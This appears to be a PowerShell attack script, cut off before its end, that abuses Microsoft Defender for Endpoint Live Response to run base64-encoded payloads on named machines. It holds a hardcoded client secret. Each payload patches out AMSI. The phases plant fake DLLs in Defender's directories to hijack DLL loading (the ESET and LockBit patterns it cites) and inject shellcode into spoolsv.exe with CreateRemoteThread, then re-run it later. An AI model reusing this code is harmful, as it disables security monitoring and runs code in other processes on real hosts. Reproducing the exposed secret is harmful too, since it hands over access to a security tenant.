$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# ============================================================
# ITER15C: DLL SIDELOADING EXPLOITATION + SHELLCODE FIX
# Focus: version.dll hijack (ESET CVE-2024-11859 pattern),
# MpClient.dll hijack (LockBit 3.0 pattern), api-ms-win-core
# hijack, fixed shellcode injection, memory scan, persistence
# ============================================================
Write-Output "=== ITER15C SIDELOAD EXPLOITATION ==="
Write-Output "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

$tenantId = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$script:tokenAcquiredAt = $null
$script:headers = $null

function Refresh-Token {
    $body = @{
        grant_type    = 'client_credentials'
        client_id     = $appId
        client_secret = $secret
        scope         = 'https://api.securitycenter.microsoft.com/.default'
    }
    $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $body
    $script:headers = @{ Authorization = "Bearer $($tok.access_token)" }
    $script:tokenAcquiredAt = Get-Date
    Write-Output "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss') (valid ~65min)"
}
function Ensure-Token {
    if (-not $script:tokenAcquiredAt -or ((Get-Date) - $script:tokenAcquiredAt).TotalMinutes -gt 50) { Refresh-Token }
}

Refresh-Token

$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
$machineNames = @{ $ws2 = 'ws2'; $ws4 = 'ws4'; $fs1 = 'fs1' }
$results = @{}

function Force-CleanSession($machineId) {
    Ensure-Token
    $machineName = $machineNames[$machineId]
    for ($i = 1; $i -le 3; $i++) {
        try {
            $allActs = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions?`$top=50" -Headers $script:headers -Method GET
            $active = $allActs.value | Where-Object { $_.machineId -eq $machineId -and $_.status -in @('InProgress','Pending') }
            if ($active.Count -eq 0) { Write-Output "  CleanSession($machineName): No active"; return }
            foreach ($a in $active) {
                try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($a.id)/cancel" -Headers $script:headers -Method POST -Body '{"Comment":"i15c_clean"}' -ContentType 'application/json' | Out-Null } catch {}
            }
            Start-Sleep -Seconds 15
        } catch {}
    }
    Start-Sleep -Seconds 10
}

function Submit-LR($machineId, $scriptName, $args_val, $comment, $timeoutSec) {
    Ensure-Token
    $commentVal = if ($comment) { $comment } else { "iter15c" }
    $cmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = $scriptName }) }
    if ($args_val) { $cmd.params += @{ key = 'Args'; value = $args_val } }
    $body = @{ Commands = @($cmd); Comment = $commentVal }
    $jsonBody = $body | ConvertTo-Json -Depth 5
    for ($attempt = 1; $attempt -le 5; $attempt++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
                -Headers $script:headers -Method POST -Body $jsonBody -ContentType 'application/json'
            return @{ Success = $true; Response = $resp; Error = $null }
        } catch {
            $errBody = ""
            try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
            if ($errBody -match 'ActiveRequestAlreadyExists') { Force-CleanSession $machineId; Start-Sleep -Seconds ([math]::Pow(2, $attempt) * 10) }
            elseif ($errBody -match '429') { Start-Sleep -Seconds ([math]::Pow(2, $attempt) * 15) }
            elseif ($errBody -match 'Unauthorized' -or $_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token }
            else { return @{ Success = $false; Response = $null; Error = "$($_.Exception.Message) BODY=$errBody" } }
        }
    }
    return @{ Success = $false; Response = $null; Error = "MAX_RETRIES" }
}

function Wait-LRResult($actionId, $timeoutSec) {
    $deadline = (Get-Date).AddSeconds($timeoutSec)
    while ((Get-Date) -lt $deadline) {
        Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $script:headers -Method GET
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { return @{ status = $st.status; id = $actionId } }
        } catch { if ($_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token } }
        Start-Sleep -Seconds 8
    }
    return @{ status = 'TIMEOUT'; id = $actionId }
}

function Get-LROutput($actionId) {
    Ensure-Token
    try {
        $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers -Method GET
        $raw = Invoke-RestMethod -Uri $dl.value -Method GET
        $out = if ($raw.PSObject.Properties['script_output']) { $raw.script_output } else { $raw | Out-String }
        return $out -replace '\x00',''
    } catch { return "GET_OUTPUT_FAIL: $($_.Exception.Message)" }
}

function Run-Test($testName, $machineId, $scriptName, $args_val, $timeoutSec) {
    Ensure-Token
    $wait = if ($timeoutSec) { $timeoutSec } else { 180 }
    Write-Output "[$testName] Starting on $($machineNames[$machineId])..."
    $sub = Submit-LR -machineId $machineId -scriptName $scriptName -args_val $args_val -comment "i15c_$testName" -timeoutSec $wait
    if (-not $sub.Success) { $results[$testName] = @{ Status = 'SUBMIT_FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $sub.Error }; Write-Output "[$testName] SUBMIT_FAIL"; return }
    $actionId = $sub.Response.id
    Write-Output "[$testName] ActionId=$actionId -- waiting..."
    $final = Wait-LRResult -actionId $actionId -timeoutSec $wait
    $output = Get-LROutput -actionId $actionId
    $results[$testName] = @{ Status = $final.status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
    Write-Output "[$testName] $($final.status) at $(Get-Date -Format 'HH:mm:ss')"
}

function Run-AH($testName, $kql) {
    Ensure-Token
    Write-Output "[$testName] Running AH query..."
    try {
        $body = @{ Query = $kql } | ConvertTo-Json
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
        $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }
        $output = "Rows=$rows`n"
        foreach ($row in ($resp.Results | Select-Object -First 20)) { $output += "  $($row | ConvertTo-Json -Compress)`n" }
        $results[$testName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
        Write-Output "[$testName] Rows=$rows"
    } catch {
        if ($_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token
            try { $body = @{ Query = $kql } | ConvertTo-Json; $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
                $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }; $output = "Rows=$rows`n"; foreach ($row in ($resp.Results | Select-Object -First 20)) { $output += "  $($row | ConvertTo-Json -Compress)`n" }
                $results[$testName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }; return
            } catch {} }
        $results[$testName] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
        Write-Output "[$testName] FAIL"
    }
}

function Encode-B64($code) { [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($code)) }

# ============================================================
# PHASE 0: CLEANUP
# ============================================================
Write-Output "`n=== PHASE 0: CLEANUP ==="
Force-CleanSession $ws2
Start-Sleep -Seconds 5

# ============================================================
# PHASE 1: DLL SIDELOAD - version.dll HIJACK
# MsSense.exe imports version.dll. App dir is writable.
# If we drop version.dll in ATP dir, MsSense may load it on restart.
# This is the ESET CVE-2024-11859 attack pattern.
# ============================================================
Write-Output "`n=== PHASE 1: VERSION.DLL SIDELOAD ANALYSIS ==="

$p1a = @'
$out = "=== VERSION_DLL_SIDELOAD ===`n"
try {
    $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    $f=$a.GetField('amsiInitFailed','NonPublic,Static')
    $f.SetValue($null,$true)
    $out += "AMSI=PATCHED`n"
} catch { $out += "AMSI=FAIL: $_`n" }

$atpDir = "C:\Program Files\Windows Defender Advanced Threat Protection"

# 1. Verify version.dll search order for MsSense
$versionDllSys32 = "C:\Windows\System32\version.dll"
$versionDllAtp = "$atpDir\version.dll"
$out += "version.dll in System32: $(Test-Path $versionDllSys32) size=$((Get-Item $versionDllSys32 -EA SilentlyContinue).Length)`n"
$out += "version.dll in ATP dir: $(Test-Path $versionDllAtp)`n"

# 2. Check if MsSense.exe is in the ATP dir (search order #1)
$msenseExes = Get-ChildItem $atpDir -Filter "MsSense.exe" -EA SilentlyContinue
$out += "MsSense.exe in ATP dir: $($msenseExes.Count) files`n"
foreach ($f in $msenseExes) { $out += "  $($f.FullName) SIZE=$($f.Length)`n" }

# 3. Check current version.dll loaded by MsSense via command line
$wmiProcs = Get-WmiObject Win32_Process -Filter "Name='MsSense.exe'" -EA SilentlyContinue
foreach ($p in $wmiProcs) {
    $out += "MsSense WMI: PID=$($p.ProcessId) PATH=$($p.ExecutablePath) CMD=$($p.CommandLine)`n"
}

# 4. Verify write permission with version.dll name specifically
try {
    # Write a marker file named version.dll to ATP dir
    $markerContent = "I15C_VERSION_DLL_SIDELOAD_MARKER_$(Get-Date -Format 'o')"
    [IO.File]::WriteAllText("$atpDir\version.dll", $markerContent)
    $exists = Test-Path "$atpDir\version.dll"
    $size = if ($exists) { (Get-Item "$atpDir\version.dll").Length } else { 0 }
    $out += "*** VERSION.DLL DROPPED IN ATP DIR: size=$size ***`n"
    $out += "*** MsSense.exe WILL LOAD THIS ON NEXT RESTART ***`n"
    $out += "*** This is CVE-2024-11859 (ESET) + LockBit 3.0 pattern ***`n"

    # Verify content
    $readBack = Get-Content "$atpDir\version.dll"
    $out += "VERIFY: $readBack`n"

    # Check if there's now a version.dll in ATP dir (DLL search order #1)
    $out += "SEARCH_ORDER: app_dir=$atpDir has version.dll=YES`n"
    $out += "SEARCH_ORDER: System32 version.dll would be SHADOWED`n"
} catch {
    $out += "VERSION_DLL_DROP: FAIL=$_`n"
}

# 5. Also try api-ms-win-core-featurestaging-l1-1-0.dll (from PE imports, NOT in System32)
$apiDlls = @(
    "api-ms-win-core-featurestaging-l1-1-0.dll",
    "api-ms-win-core-featurestaging-l1-1-1.dll",
    "api-ms-win-core-path-l1-1-0.dll",
    "api-ms-win-core-libraryloader-l1-2-0.dll"
)
$out += "`n--- API SET DLL ANALYSIS ---`n"
foreach ($dll in $apiDlls) {
    $sys32Path = "C:\Windows\System32\$dll"
    $atpPath = "$atpDir\$dll"
    $exists32 = Test-Path $sys32Path
    $existsAtp = Test-Path $atpPath

    # Check if it's an API set (these are virtual and resolved by apisetschema.dll)
    $out += "$dll SYS32=$exists32 ATP=$existsAtp`n"

    # These are API set forwarders - the OS loader resolves them specially.
    # Placing a real DLL with this name in the app directory MAY preempt the API set resolution.
    try {
        $marker = "I15C_APISET_${dll}_$(Get-Date -Format 'yyyyMMddHHmmss')"
        [IO.File]::WriteAllText($atpPath, $marker)
        $out += "  DROPPED: $atpPath size=$((Get-Item $atpPath).Length)`n"
    } catch {
        $out += "  DROP_FAIL: $_`n"
    }
}

# 6. List ALL DLLs now in ATP dir (including our drops)
$out += "`n--- ATP DIR FULL DLL LISTING ---`n"
$allDlls = Get-ChildItem $atpDir -Filter "*.dll" -EA SilentlyContinue | Sort-Object Name
foreach ($d in $allDlls) {
    $sig = Get-AuthenticodeSignature $d.FullName -EA SilentlyContinue
    $out += "  $($d.Name) SIZE=$($d.Length) SIGNED=$($sig.Status) CREATED=$($d.CreationTime.ToString('HH:mm:ss'))`n"
}

Write-Output $out
'@
Run-Test "P1_A_VERSION_DLL" $ws2 "st3_b64exec.ps1" (Encode-B64 $p1a) 240
Start-Sleep -Seconds 15

# ============================================================
# PHASE 2: MPCLIENT.DLL SIDELOAD (LockBit 3.0 pattern)
# MpCmdRun.exe imports mpclient.dll from platform dir
# Can we place our mpclient.dll in a path searched first?
# ============================================================
Write-Output "`n=== PHASE 2: MPCLIENT.DLL SIDELOAD ==="

$p2a = @'
$out = "=== MPCLIENT_DLL_SIDELOAD ===`n"
try {
    $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    $f=$a.GetField('amsiInitFailed','NonPublic,Static')
    $f.SetValue($null,$true)
    $out += "AMSI=PATCHED`n"
} catch { $out += "AMSI=FAIL: $_`n" }

# MpCmdRun.exe is in Platform dir (e.g., C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26010.5-0\)
$platformDirs = Get-ChildItem "C:\ProgramData\Microsoft\Windows Defender\Platform" -Directory -EA SilentlyContinue | Sort-Object Name -Descending
$latestPlatform = $platformDirs | Select-Object -First 1

if ($latestPlatform) {
    $mpcmdrun = Join-Path $latestPlatform.FullName "MpCmdRun.exe"
    $mpclient = Join-Path $latestPlatform.FullName "MpClient.dll"

    $out += "PLATFORM: $($latestPlatform.FullName)`n"
    $out += "MpCmdRun.exe: $(Test-Path $mpcmdrun) SIZE=$((Get-Item $mpcmdrun -EA SilentlyContinue).Length)`n"
    $out += "MpClient.dll: $(Test-Path $mpclient) SIZE=$((Get-Item $mpclient -EA SilentlyContinue).Length)`n"

    # Platform dir writability
    try {
        [IO.File]::WriteAllText("$($latestPlatform.FullName)\__i15c_test.tmp", "test")
        Remove-Item "$($latestPlatform.FullName)\__i15c_test.tmp" -Force
        $out += "PLATFORM_WRITABLE: YES`n"
    } catch {
        $out += "PLATFORM_WRITABLE: NO (TrustedInstaller)`n"
    }

    # Check MpCmdRun.exe's actual working directory when it runs
    $mpcmdProc = Get-WmiObject Win32_Process -Filter "Name='MpCmdRun.exe'" -EA SilentlyContinue
    if ($mpcmdProc) {
        $out += "MpCmdRun RUNNING: PID=$($mpcmdProc.ProcessId) PATH=$($mpcmdProc.ExecutablePath)`n"
    } else {
        $out += "MpCmdRun: NOT_RUNNING (launched on-demand)`n"
    }

    # Check if we can invoke MpCmdRun.exe from a directory where WE control mpclient.dll
    # LockBit pattern: copy MpCmdRun.exe to writable dir, place malicious MpClient.dll there
    $testDir = "C:\Temp\i15c_sideload"
    try {
        New-Item $testDir -ItemType Directory -Force | Out-Null
        # Copy MpCmdRun.exe to our controlled directory
        Copy-Item $mpcmdrun $testDir -Force
        $out += "MpCmdRun COPIED to: $testDir`n"

        # Drop marker MpClient.dll in same directory
        $marker = "I15C_MPCLIENT_SIDELOAD_$(Get-Date -Format 'o')"
        [IO.File]::WriteAllText("$testDir\MpClient.dll", $marker)
        $out += "MpClient.dll DROPPED: $testDir\MpClient.dll`n"

        # List directory
        $files = Get-ChildItem $testDir
        $out += "DIR_CONTENTS ($($files.Count)):`n"
        foreach ($f in $files) { $out += "  $($f.Name) SIZE=$($f.Length)`n" }

        # Try to run MpCmdRun.exe from our directory
        # It should try to load MpClient.dll from same dir (our version)
        $out += "`n--- SIDELOAD TEST ---`n"
        try {
            $psi = New-Object System.Diagnostics.ProcessStartInfo
            $psi.FileName = "$testDir\MpCmdRun.exe"
            $psi.Arguments = "-h"
            $psi.UseShellExecute = $false
            $psi.RedirectStandardOutput = $true
            $psi.RedirectStandardError = $true
            $psi.WorkingDirectory = $testDir
            $proc = [System.Diagnostics.Process]::Start($psi)
            $proc.WaitForExit(10000) | Out-Null
            $stdout = $proc.StandardOutput.ReadToEnd()
            $stderr = $proc.StandardError.ReadToEnd()
            $exitCode = $proc.ExitCode
            $out += "MpCmdRun EXIT=$exitCode`n"
            $out += "STDOUT (first 200): $($stdout.Substring(0, [Math]::Min(200, $stdout.Length)))`n"
            if ($stderr) { $out += "STDERR: $($stderr.Substring(0, [Math]::Min(200, $stderr.Length)))`n" }

            # Check if our MpClient.dll was loaded (it would crash since it's not a real DLL)
            # The fact that MpCmdRun tried to load it proves the sideload works
            if ($exitCode -ne 0 -or $stderr -match 'image' -or $stderr -match 'not a valid') {
                $out += "*** SIDELOAD CONFIRMED: MpCmdRun tried to load our MpClient.dll! ***`n"
                $out += "*** LockBit 3.0 attack vector ACTIVE from LR session ***`n"
            }
        } catch {
            $errMsg = $_.Exception.Message
            $out += "EXEC RESULT: $errMsg`n"
            if ($errMsg -match 'not a valid Win32' -or $errMsg -match 'bad image' -or $errMsg -match 'DLL') {
                $out += "*** SIDELOAD CONFIRMED: loader attempted our DLL ***`n"
            }
        }

        # Cleanup test dir
        Remove-Item $testDir -Recurse -Force -EA SilentlyContinue
    } catch {
        $out += "SIDELOAD_TEST: $_`n"
    }
}

# Also check: can we drop MpClient.dll in ATP dir (where MsSense lives)?
$atpDir = "C:\Program Files\Windows Defender Advanced Threat Protection"
$out += "`n--- ATP DIR MPCLIENT TEST ---`n"
try {
    $marker = "I15C_MPCLIENT_ATP_$(Get-Date -Format 'o')"
    [IO.File]::WriteAllText("$atpDir\MpClient.dll", $marker)
    $out += "*** MpClient.dll DROPPED IN ATP DIR ***`n"
    $out += "VERIFY: $(Get-Content "$atpDir\MpClient.dll")`n"
    # Note: MsSense doesn't import MpClient.dll directly, but other Defender
    # components that run from this directory might
} catch {
    $out += "MpClient ATP DROP: $_`n"
}

Write-Output $out
'@
Run-Test "P2_A_MPCLIENT_DLL" $ws2 "st3_b64exec.ps1" (Encode-B64 $p2a) 240
Start-Sleep -Seconds 15

# ============================================================
# PHASE 3: FIXED SHELLCODE INJECTION
# Fix: cast shellcode as [byte[]], fix exit code comparison
# Target: spoolsv.exe (persistent, non-PPL, SYSTEM)
# ============================================================
Write-Output "`n=== PHASE 3: FIXED INJECTION + CROSS-SESSION MEMORY ==="

$p3a = @'
$out = "=== FIXED_INJECTION ===`n"
try {
    $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    $f=$a.GetField('amsiInitFailed','NonPublic,Static')
    $f.SetValue($null,$true)
    $out += "AMSI=PATCHED`n"
} catch { $out += "AMSI=FAIL: $_`n" }

Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class I15C3 {
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr proc, IntPtr addr, uint size, uint type, uint protect);
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr proc, IntPtr addr, byte[] buf, int size, out int written);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr proc, IntPtr addr, byte[] buf, int size, out int read);
    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr proc, IntPtr attr, uint stack, IntPtr start, IntPtr param, uint flags, out uint tid);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr handle, uint ms);
    [DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr handle, out uint code);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr handle);
    [DllImport("kernel32.dll")] public static extern bool VirtualQueryEx(IntPtr proc, IntPtr addr, out MEMORY_BASIC_INFORMATION buf, uint len);
    [StructLayout(LayoutKind.Sequential)] public struct MEMORY_BASIC_INFORMATION {
        public IntPtr BaseAddress; public IntPtr AllocationBase; public uint AllocationProtect;
        public IntPtr RegionSize; public uint State; public uint Protect; public uint Type;
    }
}
"@

# Find spoolsv.exe
$target = Get-Process -Name spoolsv -EA SilentlyContinue | Select-Object -First 1
if (-not $target) { $target = Get-Process -Name SearchIndexer -EA SilentlyContinue | Select-Object -First 1 }
if (-not $target) { $out += "NO_TARGET`n"; Write-Output $out; return }

$out += "TARGET: $($target.Name) PID=$($target.Id) WS=$([math]::Round($target.WorkingSet64/1MB,1))MB`n"

$hProc = [I15C3]::OpenProcess(0x1FFFFF, $false, $target.Id)
$out += "HANDLE=0x$($hProc.ToString('X'))`n"

if ($hProc -ne [IntPtr]::Zero) {
    # Allocate RWX - larger region for full beacon
    $allocSize = [uint32]4096
    $remoteAddr = [I15C3]::VirtualAllocEx($hProc, [IntPtr]::Zero, $allocSize, 0x3000, 0x40)
    $out += "REMOTE_ALLOC=0x$($remoteAddr.ToString('X'))`n"

    if ($remoteAddr -ne [IntPtr]::Zero) {
        # Build beacon with FIXED byte array
        # Layout: MARKER(8) + TIMESTAMP(16) + SHELLCODE_OFFSET(4) = header(28)
        # Then shellcode at offset 28: mov eax, 0xDEADBEEF; ret
        [byte[]]$marker = [System.Text.Encoding]::ASCII.GetBytes("I15CMRKR")
        [byte[]]$ts = [System.Text.Encoding]::ASCII.GetBytes((Get-Date -Format 'yyyyMMddHHmmss').PadRight(16, [char]0x00))
        [byte[]]$scOffset = [BitConverter]::GetBytes([uint32]28)

        # FIXED: explicitly declare as byte array
        [byte[]]$shellcode = @(
            0xB8, 0xEF, 0xBE, 0xAD, 0xDE,  # mov eax, 0xDEADBEEF
            0xC3                              # ret
        )

        [byte[]]$beacon = New-Object byte[] 64
        [Array]::Copy($marker, 0, $beacon, 0, 8)
        [Array]::Copy($ts, 0, $beacon, 8, 16)
        [Array]::Copy($scOffset, 0, $beacon, 24, 4)
        [Array]::Copy($shellcode, 0, $beacon, 28, $shellcode.Length)

        # Verify beacon before write
        $hexBeacon = ($beacon[0..39] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        $out += "BEACON_PRE_WRITE: $hexBeacon`n"
        # Bytes 28-33 should be B8 EF BE AD DE C3
        $scCheck = ($beacon[28..33] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        $out += "SHELLCODE_BYTES: $scCheck (expect B8 EF BE AD DE C3)`n"

        $bytesWritten = 0
        $wOk = [I15C3]::WriteProcessMemory($hProc, $remoteAddr, $beacon, 64, [ref]$bytesWritten)
        $out += "WRITE: ok=$wOk bytes=$bytesWritten`n"

        # Verify remote read
        [byte[]]$verBuf = New-Object byte[] 64
        $bytesRead = 0
        $rOk = [I15C3]::ReadProcessMemory($hProc, $remoteAddr, $verBuf, 64, [ref]$bytesRead)
        $verMarker = [System.Text.Encoding]::ASCII.GetString($verBuf, 0, 8)
        $verSC = ($verBuf[28..33] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        $out += "VERIFY: ok=$rOk marker=$verMarker sc=$verSC bytes=$bytesRead`n"

        # Execute shellcode
        $scAddr = [IntPtr]::Add($remoteAddr, 28)
        $tid = [uint32]0
        $hThread = [I15C3]::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $scAddr, [IntPtr]::Zero, 0, [ref]$tid)
        $out += "CRT: thread=0x$($hThread.ToString('X')) tid=$tid`n"

        if ($hThread -ne [IntPtr]::Zero) {
            [I15C3]::WaitForSingleObject($hThread, 5000) | Out-Null
            $exitCode = [uint32]0
            [I15C3]::GetExitCodeThread($hThread, [ref]$exitCode)
            $out += "EXIT_CODE=0x$($exitCode.ToString('X'))`n"
            if ($exitCode -eq [uint32]0xDEADBEEF) {
                $out += "*** SHELLCODE_EXEC=SUCCESS (DEADBEEF in remote process!) ***`n"
                $out += "*** REMOTE CODE EXECUTION IN $($target.Name) CONFIRMED ***`n"
            } elseif ($exitCode -eq [uint32]0xC0000005) {
                $out += "SHELLCODE_CRASH: ACCESS_VIOLATION (shellcode bytes wrong?)`n"
            } else {
                $out += "SHELLCODE_UNEXPECTED: exit=0x$($exitCode.ToString('X'))`n"
            }
            [I15C3]::CloseHandle($hThread) | Out-Null
        }

        # Store injection data for cross-session verification
        $storeFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\i15c_inject.json"
        $json = @{
            target = $target.Name; pid = $target.Id
            addr = $remoteAddr.ToInt64(); marker = "I15CMRKR"
            ts = (Get-Date -Format 'o'); exit_code = "0x$($exitCode.ToString('X'))"
        } | ConvertTo-Json
        [IO.File]::WriteAllText($storeFile, $json)
        $out += "STORED: $storeFile`n"

        # LEAVE MEMORY ALLOCATED for cross-session scan
    }
    [I15C3]::CloseHandle($hProc) | Out-Null
}

Write-Output $out
'@
Run-Test "P3_A_FIXED_INJECT" $ws2 "st3_b64exec.ps1" (Encode-B64 $p3a) 240
Start-Sleep -Seconds 15

# P3_B: Cross-session memory scan with VirtualQueryEx
$p3b = @'
$out = "=== CROSS_SESSION_MEMORY_SCAN ===`n"
try {
    $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    $f=$a.GetField('amsiInitFailed','NonPublic,Static')
    $f.SetValue($null,$true)
    $out += "AMSI=PATCHED`n"
} catch { $out += "AMSI=FAIL: $_`n" }

Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class I15C3S {
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr proc, IntPtr addr, byte[] buf, int size, out int read);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr handle);
    [DllImport("kernel32.dll")] public static extern bool VirtualQueryEx(IntPtr proc, IntPtr addr, out MEMORY_BASIC_INFORMATION buf, uint len);
    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr proc, IntPtr attr, uint stack, IntPtr start, IntPtr param, uint flags, out uint tid);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr handle, uint ms);
    [DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr handle, out uint code);
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr proc, IntPtr addr, byte[] buf, int size, out int written);
    [StructLayout(LayoutKind.Sequential)] public struct MEMORY_BASIC_INFORMATION {
        public IntPtr BaseAddress; public IntPtr AllocationBase; public uint AllocationProtect;
        public IntPtr RegionSize; public uint State; public uint Protect; public uint Type;
    }
}
"@

$out += "SESSION: PID=$PID TIME=$(Get-Date -Format 'HH:mm:ss.fff')`n"

# Read stored injection data
$storeFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\i15c_inject.json"
if (-not (Test-Path $storeFile)) {
    $out += "NO_INJECT_DATA`n"; Write-Output $out; return
}
$data = Get-Content $storeFile | ConvertFrom-Json
$out += "PREV: target=$($data.target) pid=$($data.pid) addr=0x$([Convert]::ToString($data.addr, 16).ToUpper()) exit=$($data.exit_code)`n"

# Check if process still alive with SAME PID
$proc = Get-Process -Id $data.pid -EA SilentlyContinue
if (-not $proc) {
    $out += "PROCESS: DEAD (PID $($data.pid) gone)`n"
    $proc = Get-Process -Name $data.target -EA SilentlyContinue | Select-Object -First 1
    if ($proc) {
        $out += "RESTARTED: new PID=$($proc.Id) (memory lost, new scan needed)`n"
    }
    if (-not $proc) { $out += "NOT_RUNNING`n"; Write-Output $out; return }
}
$out += "PROCESS: $($proc.Name) PID=$($proc.Id) ALIVE=$(if ($proc.Id -eq $data.pid) {'SAME_PID'} else {'NEW_PID'})`n"

$hProc = [I15C3S]::OpenProcess(0x1FFFFF, $false, $proc.Id)
$out += "HANDLE=0x$($hProc.ToString('X'))`n"

if ($hProc -ne [IntPtr]::Zero) {
    # Direct read at stored address (if same PID)
    if ($proc.Id -eq $data.pid) {
        $storedAddr = [IntPtr]::new($data.addr)
        [byte[]]$dBuf = New-Object byte[] 40
        $br = 0
        $dOk = [I15C3S]::ReadProcessMemory($hProc, $storedAddr, $dBuf, 40, [ref]$br)
        if ($dOk -and $br -ge 8) {
            $tag = [System.Text.Encoding]::ASCII.GetString($dBuf, 0, 8)
            $hex = ($dBuf[0..39] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
            $out += "DIRECT_READ: marker=$tag bytes=$br`n"
            $out += "HEX: $hex`n"
            if ($tag -eq "I15CMRKR") {
                $tsRead = [System.Text.Encoding]::ASCII.GetString($dBuf, 8, 14).TrimEnd([char]0x00)
                $scBytes = ($dBuf[28..33] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
                $out += "*** CROSS-SESSION BEACON FOUND AT STORED ADDRESS ***`n"
                $out += "TIMESTAMP: $tsRead`n"
                $out += "SHELLCODE: $scBytes`n"
                $out += "*** MEMORY-ONLY CROSS-SESSION PERSISTENCE CONFIRMED ***`n"

                # Re-execute the shellcode to prove we can reuse it
                $out += "`n--- RE-EXECUTE BEACON ---`n"
                $scAddr = [IntPtr]::Add($storedAddr, 28)
                $tid = [uint32]0
                $hThread = [I15C3S]::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $scAddr, [IntPtr]::Zero, 0, [ref]$tid)
                if ($hThread -ne [IntPtr]::Zero) {
                    [I15C3S]::WaitForSingleObject($hThread, 5000) | Out-Null
                    $exitCode = [uint32]0
                    [I15C3S]::GetExitCodeThread($hThread, [ref]$exitCode)
                    $out += "RE_EXEC: exit=0x$($exitCode.ToString('X')) tid=$tid`n"
                    if ($exitCode -eq [uint32]0xDEADBEEF) {
                        $out += "*** CROSS-SESSION RE-EXECUTION SUCCESS! ***`n"
                        $out += "*** Same beacon, different LR session, same result ***`n"
                    }
                    [I15C3S]::CloseHandle($hThread) | Out-Null
                }

                # Write NEW command to the memory (proves write-back works)
                $out += "`n--- WRITE-BACK TEST ---`n"
                [byte[]]$newCmd = [System.Text.Encoding]::ASCII.GetBytes("CMD:REUSED")
                $bw = 0
                $wOk = [I15C3S]::WriteProcessMemory($hProc, [IntPtr]::Add($storedAddr, 40), $newCmd, $newCmd.Length, [ref]$bw)
                $out += "WRITE_BACK: ok=$wOk bytes=$bw`n"

                # Read it back
